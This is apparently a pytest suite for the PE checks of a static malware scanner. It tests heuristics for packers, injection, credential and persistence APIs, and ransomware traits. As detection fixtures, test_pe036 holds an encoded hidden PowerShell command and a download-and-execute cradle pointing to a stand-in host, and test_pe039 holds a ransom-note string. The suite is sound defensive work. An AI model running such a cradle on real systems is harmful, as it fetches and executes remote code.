"""Model-level tests for the PE family (catalog 8.3). No sample is ever executed."""

from __future__ import annotations

from collections.abc import Callable
from dataclasses import replace
from typing import Any

import pytest

from malscope.checks.pe import (
    pe_001_packer_section as p001,
)
from malscope.checks.pe import (
    pe_002_nonstandard_section as p002,
)
from malscope.checks.pe import (
    pe_003_high_entropy_section as p003,
)
from malscope.checks.pe import (
    pe_004_empty_raw_large_virtual as p004,
)
from malscope.checks.pe import (
    pe_005_rwx_section as p005,
)
from malscope.checks.pe import (
    pe_006_entry_point_anomaly as p006,
)
from malscope.checks.pe import (
    pe_007_minimal_imports as p007,
)
from malscope.checks.pe import (
    pe_008_ordinal_imports as p008,
)
from malscope.checks.pe import (
    pe_009_shellcode_loader_apis as p009,
)
from malscope.checks.pe import (
    pe_010_injection_apis as p010,
)
from malscope.checks.pe import (
    pe_011_anti_debug_apis as p011,
)
from malscope.checks.pe import (
    pe_012_collection_apis as p012,
)
from malscope.checks.pe import (
    pe_013_credential_apis as p013,
)
from malscope.checks.pe import (
    pe_014_discovery_apis as p014,
)
from malscope.checks.pe import (
    pe_015_persistence_apis as p015,
)
from malscope.checks.pe import (
    pe_016_network_apis as p016,
)
from malscope.checks.pe import (
    pe_017_defense_evasion as p017,
)
from malscope.checks.pe import (
    pe_018_driver_kernel_apis as p018,
)
from malscope.checks.pe import (
    pe_019_suspicious_exports as p019,
)
from malscope.checks.pe import (
    pe_021_tls_callback as p021,
)
from malscope.checks.pe import (
    pe_022_timestamp_anomaly as p022,
)
from malscope.checks.pe import (
    pe_023_versioninfo_spoof as p023,
)
from malscope.checks.pe import (
    pe_024_resource_payload as p024,
)
from malscope.checks.pe import (
    pe_026_overlay as p026,
)
from malscope.checks.pe import (
    pe_027_data_after_signature as p027,
)
from malscope.checks.pe import (
    pe_028_unsigned as p028,
)
from malscope.checks.pe import (
    pe_030_missing_mitigations as p030,
)
from malscope.checks.pe import (
    pe_032_manifest_elevation as p032,
)
from malscope.checks.pe import (
    pe_033_driver_checksum as p033,
)
from malscope.checks.pe import (
    pe_034_runtime_wrapper as p034,
)
from malscope.checks.pe import (
    pe_036_embedded_powershell as p036,
)
from malscope.checks.pe import (
    pe_037_api_strings as p037,
)
from malscope.checks.pe import (
    pe_039_ransomware_profile as p039,
)
from malscope.checks.pe import (
    pe_040_signature_present as p040,
)
from malscope.checks.pe._patterns import norm_api
from malscope.core.check import CheckOutcome
from malscope.core.context import ArtifactFeatures, ScanSettings
from malscope.core.enums import CheckStatus, Severity
from malscope.core.filetypes import FileType
from malscope.core.modelkeys import PE, TEXT
from malscope.core.parsed import PeExport, PeImport, PeModel, PeResource, PeSection, TextView
from malscope.testing import make_check_context

F = FileType
HIT, PASSED, NA = CheckStatus.HIT, CheckStatus.PASSED, CheckStatus.NOT_APPLICABLE
TEXT_RX = PeSection(".text", 0x1000, 0x2000, 0x400, 0x2000, 0x60000020, 6.1)
DATA = PeSection(".data", 0x3000, 0x1000, 0x2400, 0x1000, 0xC0000040, 3.0)


def pe(**kw: Any) -> PeModel:
    base: dict[str, Any] = dict(
        machine=0x14C,
        is_64bit=False,
        is_dll=False,
        is_driver=False,
        subsystem=2,
        timestamp=1_600_000_000,
        entry_point_rva=0x1000,
        image_base=0x400000,
        dll_characteristics=0x4140,
        checksum=0,
        computed_checksum=None,
        sections=(TEXT_RX, DATA),
        imports=(),
        exports=(),
        resources=(),
        overlay_offset=None,
        overlay_size=0,
        has_tls_callbacks=False,
    )
    base.update(kw)
    return PeModel(**base)


def imps(*names: str, dll: str = "kernel32.dll") -> tuple[PeImport, ...]:
    return tuple(PeImport(dll, n, norm_api(n), None) for n in names)


def run(
    fn: Callable[..., CheckOutcome],
    model: PeModel,
    real: FileType = F.PE_EXE,
    text: str | None = None,
    data: bytes = b"",
    **kw: Any,
) -> CheckOutcome:
    models: dict[Any, Any] = {PE: model}
    if text is not None:
        models[TEXT] = TextView(text=text)
    spec = fn.__malscope_spec__  # type: ignore[attr-defined]
    return fn(make_check_context(real, data, models=models, check_id=spec.id, **kw))


def sev(out: CheckOutcome) -> Severity | None:
    return out.drafts[0].severity


def test_no_pe_check_requires_pefile() -> None:
    """ADR-22: stdlib backend, so no ``requires=("pefile",)`` anywhere."""
    for mod in (p001, p005, p010, p024, p040):
        fn = next(v for v in vars(mod).values() if hasattr(v, "__malscope_spec__"))
        assert "pefile" not in fn.__malscope_spec__.requires


def test_pe001_upx_low_other_medium() -> None:
    upx = pe(sections=(PeSection("UPX0", 0x1000, 0x10000, 0x400, 0, 0xE0000080, 0.0), TEXT_RX))
    out = run(p001.pe_packer_section, upx)
    assert out.status is HIT and sev(out) is Severity.LOW
    vmp = run(p001.pe_packer_section, pe(sections=(PeSection(".vmp0", 0x1000, 1, 0, 0, 0, 0.0),)))
    assert vmp.status is HIT and sev(vmp) is None
    assert run(p001.pe_packer_section, pe()).status is PASSED


def test_pe002_names() -> None:
    odd = pe(
        sections=(
            TEXT_RX,
            PeSection("\x00\x00", 0, 0, 0, 0, 0, 0.0),
            PeSection("xqzt", 0, 0, 0, 0, 0, 0.0),
        )
    )
    out = run(p002.pe_nonstandard_section, odd)
    assert out.status is HIT and len(out.drafts[0].evidence) == 2
    assert (
        run(
            p002.pe_nonstandard_section,
            pe(sections=(TEXT_RX, PeSection("/123", 0, 0, 0, 0, 0, 0.0))),
        ).status
        is PASSED
    )


def test_pe003_threshold_and_escalation() -> None:
    hi = PeSection(".text", 0x1000, 0x2000, 0x400, 0x2000, 0x60000020, 7.2)
    assert sev(run(p003.pe_high_entropy_section, pe(sections=(hi,)))) is Severity.MEDIUM
    data_hi = PeSection(".data", 0x1000, 0x2000, 0x400, 0x2000, 0xC0000040, 7.5)
    assert sev(run(p003.pe_high_entropy_section, pe(sections=(data_hi,)))) is None
    below = replace(hi, entropy=7.19)
    assert run(p003.pe_high_entropy_section, pe(sections=(below,))).status is PASSED
    small = replace(hi, raw_size=1023)
    assert run(p003.pe_high_entropy_section, pe(sections=(small,))).status is PASSED


def test_pe004_boundaries() -> None:
    upx0 = PeSection("UPX0", 0x1000, 64 * 1024, 0x400, 0, 0xE0000080, 0.0)
    assert run(p004.pe_empty_raw_large_virtual, pe(sections=(upx0,))).status is HIT
    small = replace(upx0, virtual_size=64 * 1024 - 1)
    assert run(p004.pe_empty_raw_large_virtual, pe(sections=(small,))).status is PASSED
    bss = PeSection(".bss", 0x1000, 1 << 20, 0, 0, 0xC0000080, 0.0)
    assert run(p004.pe_empty_raw_large_virtual, pe(sections=(bss,))).status is PASSED


def test_pe005_no_pefile_requirement_and_behaviour() -> None:
    rwx = PeSection("UPX1", 0x1000, 0x2000, 0x400, 0x2000, 0xE0000020, 7.9)
    assert p005.pe_rwx_section.__malscope_spec__.requires == ()  # type: ignore[attr-defined]
    assert sev(run(p005.pe_rwx_section, pe(sections=(rwx,)))) is Severity.HIGH
    assert run(p005.pe_rwx_section, pe()).status is PASSED


def test_pe006_cases() -> None:
    assert run(p006.pe_entry_point_anomaly, pe(entry_point_rva=0x9000)).status is HIT
    assert run(p006.pe_entry_point_anomaly, pe(entry_point_rva=0x3000)).status is HIT  # .data
    assert run(p006.pe_entry_point_anomaly, pe(entry_point_rva=0)).status is HIT
    dll0 = pe(entry_point_rva=0, is_dll=True, exports=(PeExport("f", 1),))
    assert run(p006.pe_entry_point_anomaly, dll0, real=F.PE_DLL).status is PASSED
    res_only = pe(is_dll=True, sections=(DATA,))
    assert run(p006.pe_entry_point_anomaly, res_only, real=F.PE_DLL).status is NA
    assert run(p006.pe_entry_point_anomaly, pe()).status is PASSED


def test_pe007_minimal_and_go_exclusion() -> None:
    m = pe(imports=imps("LoadLibraryA", "GetProcAddress"))
    assert run(p007.pe_minimal_imports, m, text="").status is HIT
    assert run(p007.pe_minimal_imports, m, text="Go build ID: abc").status is PASSED
    many = pe(imports=imps("LoadLibraryA", "GetProcAddress", *[f"Func{i}" for i in range(9)]))
    assert run(p007.pe_minimal_imports, many, text="").status is PASSED  # 11 > 10
    assert run(p007.pe_minimal_imports, pe(), data=b"\x00" * 10240, text="").status is HIT
    assert run(p007.pe_minimal_imports, pe(), data=b"\x00" * 10239, text="").status is PASSED


def test_pe008_ordinals_boundary() -> None:
    ords = tuple(PeImport("evil.dll", None, None, i) for i in range(5))
    assert run(p008.pe_ordinal_imports, pe(imports=ords + imps(*"ABCDE"))).status is HIT
    assert run(p008.pe_ordinal_imports, pe(imports=ords[:4])).status is PASSED
    ws = tuple(PeImport("ws2_32.dll", None, None, i) for i in range(20))
    assert run(p008.pe_ordinal_imports, pe(imports=ws)).status is PASSED


def test_pe009_and_escalation() -> None:
    base = imps("VirtualAlloc", "VirtualProtect", "CreateThread")
    assert sev(run(p009.pe_shellcode_loader_apis, pe(imports=base))) is None
    assert (
        sev(run(p009.pe_shellcode_loader_apis, pe(imports=base + imps("EnumSystemLocalesA"))))
        is Severity.HIGH
    )
    assert run(p009.pe_shellcode_loader_apis, pe(imports=base[:2])).status is PASSED


def test_pe010_patterns() -> None:
    classic = imps("OpenProcess", "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread")
    out = run(p010.pe_injection_apis, pe(imports=classic))
    assert (
        out.status is HIT
        and "injection pattern: classic remote thread" in out.drafts[0].evidence[0].value
    )
    assert (
        run(
            p010.pe_injection_apis, pe(imports=imps("NtCreateSection", "NtMapViewOfSection"))
        ).status
        is HIT
    )
    assert run(p010.pe_injection_apis, pe(imports=classic[:3])).status is PASSED
    assert p010.pe_injection_apis.__malscope_spec__.suppresses == ("PE-009",)  # type: ignore[attr-defined]


def test_pe011_boundary() -> None:
    assert (
        sev(
            run(
                p011.pe_anti_debug_apis, pe(imports=imps("IsDebuggerPresent", "OutputDebugStringA"))
            )
        )
        is None
    )
    three = imps("IsDebuggerPresent", "OutputDebugStringA", "CheckRemoteDebuggerPresent")
    assert sev(run(p011.pe_anti_debug_apis, pe(imports=three))) is Severity.MEDIUM
    assert run(p011.pe_anti_debug_apis, pe(imports=imps("CloseHandle"))).status is PASSED


def test_pe012_collection() -> None:
    assert (
        sev(run(p012.pe_collection_apis, pe(imports=imps("GetClipboardData", "OpenClipboard"))))
        is None
    )
    hook = imps("SetWindowsHookExA", "GetKeyState")
    assert sev(run(p012.pe_collection_apis, pe(imports=hook))) is Severity.HIGH
    assert run(p012.pe_collection_apis, pe(imports=imps("GetKeyState", "BitBlt"))).status is PASSED


def test_pe013_needs_strings() -> None:
    m = pe(imports=imps("MiniDumpWriteDump", dll="dbghelp.dll"))
    assert sev(run(p013.pe_credential_apis, m, text="lsass")) is Severity.HIGH
    assert (
        sev(run(p013.pe_credential_apis, pe(imports=imps("CryptUnprotectData")), text="Login Data"))
        is None
    )
    assert run(p013.pe_credential_apis, m, text="nothing").status is PASSED


def test_pe014_discovery() -> None:
    triple = imps("CreateToolhelp32Snapshot", "Process32FirstW", "Process32NextW")
    assert (
        run(
            p014.pe_discovery_apis,
            pe(imports=triple + imps("GetSystemInfo", "GlobalMemoryStatusEx")),
        ).status
        is HIT
    )
    assert run(p014.pe_discovery_apis, pe(imports=triple + imps("GetSystemInfo"))).status is PASSED


def test_pe015_persistence_and_escalation() -> None:
    reg = pe(imports=imps("RegSetValueExW", "RegOpenKeyExW", dll="advapi32.dll"))
    assert sev(run(p015.pe_persistence_apis, reg, text="")) is None
    run_key = r"Software\Microsoft\Windows\CurrentVersion\Run"
    assert sev(run(p015.pe_persistence_apis, reg, text=run_key)) is Severity.MEDIUM
    assert (
        run(p015.pe_persistence_apis, pe(imports=imps("RegSetValueExW")), text="").status is PASSED
    )


def test_pe016_network() -> None:
    assert sev(run(p016.pe_network_apis, pe(imports=imps("InternetOpenA")))) is None
    assert (
        sev(run(p016.pe_network_apis, pe(imports=imps("URLDownloadToFileW", dll="urlmon.dll"))))
        is Severity.MEDIUM
    )
    combo = imps("InternetOpenUrlA", "ShellExecuteA")
    assert sev(run(p016.pe_network_apis, pe(imports=combo))) is Severity.MEDIUM
    assert run(p016.pe_network_apis, pe(imports=imps("ShellExecuteA"))).status is PASSED


def test_pe017_evasion() -> None:
    assert (
        run(
            p017.pe_defense_evasion, pe(imports=imps("VirtualProtect")), text="AmsiScanBuffer"
        ).status
        is HIT
    )
    assert (
        run(p017.pe_defense_evasion, pe(imports=imps("SetProcessMitigationPolicy")), text="").status
        is HIT
    )
    assert (
        run(p017.pe_defense_evasion, pe(imports=imps("VirtualProtect")), text="nothing").status
        is PASSED
    )


def test_pe018_driver() -> None:
    m = pe(imports=imps("ZwTerminateProcess", "MmMapIoSpace", dll="ntoskrnl.exe"), is_driver=True)
    out = run(p018.pe_driver_kernel_apis, m, real=F.PE_DRIVER, text=r"\Device\Foo")
    assert sev(out) is Severity.HIGH
    m2 = pe(imports=imps("ZwOpenProcess", dll="ntoskrnl.exe"))
    assert sev(run(p018.pe_driver_kernel_apis, m2, real=F.PE_DRIVER, text="")) is None
    assert (
        run(
            p018.pe_driver_kernel_apis,
            pe(imports=imps("IoCreateDevice")),
            real=F.PE_DRIVER,
            text="",
        ).status
        is PASSED
    )


def test_pe019_exports() -> None:
    refl = pe(exports=(PeExport("_ReflectiveLoader@4", 1),))
    assert sev(run(p019.pe_suspicious_exports, refl, real=F.PE_DLL)) is Severity.HIGH
    rnd = pe(exports=(PeExport("xkcdqzrtplmnbv", 1),))
    assert run(p019.pe_suspicious_exports, rnd, real=F.PE_DLL).status is HIT
    fake = pe(exports=tuple(PeExport(f"Fn{i}", i, rva=0x1000) for i in range(4)))
    assert run(p019.pe_suspicious_exports, fake, real=F.PE_DLL).status is HIT
    signed = pe(
        exports=(PeExport("DllRegisterServer", 1),),
        security_dir_offset=0x5000,
        security_dir_size=100,
    )
    assert run(p019.pe_suspicious_exports, signed, real=F.PE_DLL).status is PASSED


def test_pe021_tls() -> None:
    out = run(p021.pe_tls_callback, pe(tls_callbacks=(0x403000,), has_tls_callbacks=True))
    assert out.status is HIT and "RVA 0x3000 in .data" in out.drafts[0].evidence[0].value
    assert run(p021.pe_tls_callback, pe(tls_callbacks=(0,))).status is PASSED


def test_pe022_timestamps() -> None:
    settings = ScanSettings(reference_time_utc="2026-10-30T00:00:00Z")
    assert run(p022.pe_timestamp_anomaly, pe(timestamp=0), settings=settings).status is HIT
    assert (
        run(p022.pe_timestamp_anomaly, pe(timestamp=4_070_908_800), settings=settings).status is HIT
    )
    assert (
        run(p022.pe_timestamp_anomaly, pe(timestamp=0x2A425E19), settings=settings).status is PASSED
    )
    assert (
        run(
            p022.pe_timestamp_anomaly, pe(timestamp=0, debug_entry_types=(16,)), settings=settings
        ).status
        is PASSED
    )
    far = pe(directory_timestamps={"export": 1_600_000_000 + 400 * 86400})
    assert run(p022.pe_timestamp_anomaly, far, settings=settings).status is HIT


def test_pe023_versioninfo() -> None:
    ms = pe(version_info={"CompanyName": "Microsoft Corporation"})
    assert sev(run(p023.pe_versioninfo_spoof, ms)) is Severity.HIGH
    assert (
        sev(run(p023.pe_versioninfo_spoof, pe(version_info={"OriginalFilename": "svchost.exe"})))
        is None
    )
    assert (
        run(p023.pe_versioninfo_spoof, pe(version_info={"OriginalFilename": "x.dll"})).status is HIT
    )
    signed = replace(ms, security_dir_offset=0x5000, security_dir_size=64)
    assert run(p023.pe_versioninfo_spoof, signed).status is PASSED


def test_pe024_resource_magic_and_blob() -> None:
    mz = b"MZ" + b"\x00" * 0x3A + (0x40).to_bytes(4, "little") + b"PE\x00\x00" + b"\x00" * 64
    data = b"\x00" * 0x200 + mz
    m = pe(resources=(PeResource("RT_RCDATA", "101", 1033, 0x200, len(mz), 2.0),))
    out = run(p024.pe_resource_payload, m, data=data)
    assert out.status is HIT and sev(out) is Severity.HIGH
    inst = run(p024.pe_resource_payload, m, data=data, features=ArtifactFeatures(installer="NSIS"))
    assert sev(inst) is None
    blob = pe(resources=(PeResource("RT_RCDATA", "7", 0, 0x10, 32 * 1024, 7.6),))
    assert run(p024.pe_resource_payload, blob, data=b"\x01" * 0x9000).status is HIT
    low = pe(resources=(PeResource("RT_RCDATA", "7", 0, 0x10, 32 * 1024, 7.4),))
    assert run(p024.pe_resource_payload, low, data=b"\x01" * 0x9000).status is PASSED
    icon = pe(resources=(PeResource("RT_ICON", "1", 0, 0x10, 64 * 1024, 7.9),))
    assert run(p024.pe_resource_payload, icon, data=b"\x01" * 0x11000).status is PASSED


def test_pe026_overlay_grades() -> None:
    body = b"\x00" * 0x1000
    small = pe(overlay_offset=0x1000, overlay_size=1023)
    assert run(p026.pe_overlay, small, data=body + b"A" * 1023).status is PASSED
    low = pe(overlay_offset=0x1000, overlay_size=1024)
    assert sev(run(p026.pe_overlay, low, data=body + b"A" * 1024)) is None
    mzo = pe(overlay_offset=0x1000, overlay_size=2048)
    assert sev(run(p026.pe_overlay, mzo, data=body + b"MZ" + b"\x00" * 2046)) is Severity.HIGH
    nsis = body + b"MZ" + b"\xef\xbe\xad\xdeNullsoftInst" + b"\x00" * 2000
    assert (
        sev(
            run(
                p026.pe_overlay,
                pe(overlay_offset=0x1000, overlay_size=len(nsis) - 0x1000),
                data=nsis,
            )
        )
        is None
    )


def test_pe026_certificate_excluded() -> None:
    signed = pe(
        overlay_offset=0x1000, overlay_size=4096, security_dir_offset=0x1000, security_dir_size=4096
    )
    assert run(p026.pe_overlay, signed, data=b"\x00" * 0x2000).status is PASSED


def test_pe027_and_pe028_pe040() -> None:
    signed = pe(security_dir_offset=0x1000, security_dir_size=0x100, certificate_length=0x100)
    assert run(p027.pe_data_after_signature, signed, data=b"\x00" * 0x1100).status is PASSED
    assert run(p027.pe_data_after_signature, signed, data=b"\x00" * 0x1120).status is HIT
    padded = replace(signed, certificate_length=0xF0)
    assert run(p027.pe_data_after_signature, padded, data=b"\x00" * 0x1100).status is HIT
    assert (
        run(p028.pe_unsigned, pe()).status is HIT and run(p028.pe_unsigned, signed).status is PASSED
    )
    cert = b"\x06\x03\x55\x04\x03\x0c\x0bMalscope CA"
    out = run(p040.pe_signature_present, signed, data=b"\x00" * 0x1000 + cert + b"\x00" * 0x100)
    vals = [e.value for e in out.drafts[0].evidence]
    assert "validity not verified" in vals[0] and "certificate commonName=Malscope CA" in vals
    assert run(p040.pe_signature_present, pe()).status is PASSED


def test_pe030_mitigations() -> None:
    assert run(p030.pe_missing_mitigations, pe(dll_characteristics=0x4140)).status is PASSED
    assert sev(run(p030.pe_missing_mitigations, pe(dll_characteristics=0x140))) is None
    assert (
        sev(run(p030.pe_missing_mitigations, pe(dll_characteristics=0, linker_major=14)))
        is Severity.LOW
    )
    assert sev(run(p030.pe_missing_mitigations, pe(dll_characteristics=0, linker_major=10))) is None


def test_pe032_manifest() -> None:
    admin = pe(manifest='<requestedExecutionLevel level="requireAdministrator" uiAccess="false"/>')
    assert sev(run(p032.pe_manifest_elevation, admin)) is None
    auto = pe(manifest="<autoElevate>true</autoElevate>")
    assert sev(run(p032.pe_manifest_elevation, auto)) is Severity.MEDIUM
    assert run(p032.pe_manifest_elevation, pe(manifest='level="asInvoker"')).status is PASSED


def test_pe033_checksum() -> None:
    assert (
        run(p033.pe_driver_checksum, pe(checksum=1, computed_checksum=2), real=F.PE_DRIVER).status
        is HIT
    )
    assert (
        run(p033.pe_driver_checksum, pe(checksum=2, computed_checksum=2), real=F.PE_DRIVER).status
        is PASSED
    )


def test_pe034_runtimes() -> None:
    out = run(p034.pe_runtime_wrapper, pe(), data=b"\x00\xff Go buildinf:\x00", text="")
    assert out.status is HIT and "ecosystem=Go" in out.drafts[0].evidence[0].value
    vb = run(p034.pe_runtime_wrapper, pe(imports=imps("ThunRTMain", dll="MSVBVM60.DLL")), text="")
    assert vb.status is HIT
    assert run(p034.pe_runtime_wrapper, pe(), data=b"plain", text="").status is PASSED


def test_pe036_cradle_and_alignment() -> None:
    body = "cmd /c powershell -w hidden -enc " + "A" * 40
    out = run(p036.pe_embedded_powershell, pe(), text=body)
    pids = {e.pattern_id for e in out.drafts[0].evidence}
    assert out.status is HIT and {"STR_PS_HIDDEN_01", "STR_LOLBIN_07"} <= pids
    cradle = "IEX (New-Object Net.WebClient).DownloadString('http://payload.example.invalid/x')"
    assert run(p036.pe_embedded_powershell, pe(), text=cradle).status is HIT
    assert run(p036.pe_embedded_powershell, pe(), text="powershell Get-Date").status is PASSED


def test_pe037_api_strings() -> None:
    names = "VirtualAllocEx WriteProcessMemory CreateRemoteThread"
    assert (
        sev(run(p037.pe_api_strings, pe(imports=imps(*[f"F{i}" for i in range(20)])), text=names))
        is None
    )
    minimal = pe(imports=imps("LoadLibraryA", "GetProcAddress"))
    assert sev(run(p037.pe_api_strings, minimal, text=names)) is Severity.MEDIUM
    imported = pe(imports=imps("VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"))
    assert run(p037.pe_api_strings, imported, text=names).status is PASSED


EXTS = " ".join(
    f".{e}"
    for e in [
        "doc",
        "docx",
        "xls",
        "xlsx",
        "ppt",
        "pptx",
        "pdf",
        "jpg",
        "png",
        "sql",
        "mdb",
        "accdb",
        "bak",
        "vmdk",
        "vhd",
        "vhdx",
        "zip",
        "rar",
        "7z",
        "psd",
    ]
)


@pytest.mark.parametrize(("exts", "status"), [(EXTS, HIT), (EXTS.rsplit(" ", 1)[0], PASSED)])
def test_pe039_extension_boundary(exts: str, status: CheckStatus) -> None:
    m = pe(imports=imps("FindFirstFileW", "FindNextFileW", "CryptEncrypt"))
    assert run(p039.pe_ransomware_profile, m, text=exts).status is status


def test_pe039_escalation_and_static_crypto() -> None:
    m = pe(imports=imps("FindFirstFileW", "FindNextFileW"))
    out = run(
        p039.pe_ransomware_profile,
        m,
        text="expand 32-byte k\n" + EXTS + "\nYour files have been encrypted. Pay bitcoin",
    )
    assert sev(out) is Severity.HIGH
    assert run(p039.pe_ransomware_profile, m, text=EXTS).status is PASSED  # no crypto
